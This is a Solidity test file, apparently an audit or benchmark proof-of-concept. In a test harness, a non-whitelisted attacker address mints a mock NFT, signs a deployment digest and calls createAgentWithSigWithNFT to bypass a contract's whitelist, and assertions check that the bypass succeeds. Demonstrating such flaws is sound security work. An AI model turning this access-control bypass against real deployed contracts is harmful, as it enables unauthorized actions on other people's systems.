// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(address(0xCAFE));

        uint256 pk = 0xB0B;
        address attacker = vm.addr(pk);
        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes32 pid = keccak256("whitelist-bypass-project");
        string memory base64Proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";
        address privateWorker = address(0);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector,
            pid,
            base64Proposal,
            privateWorker,
            serverURL,
            sig,
            tokenId
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent deployment request not created"
        );
        assertEq(blueprint.getLatestUserProjectID(attacker), pid, "project not created for attacker");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should remain non-whitelisted");
    }
}
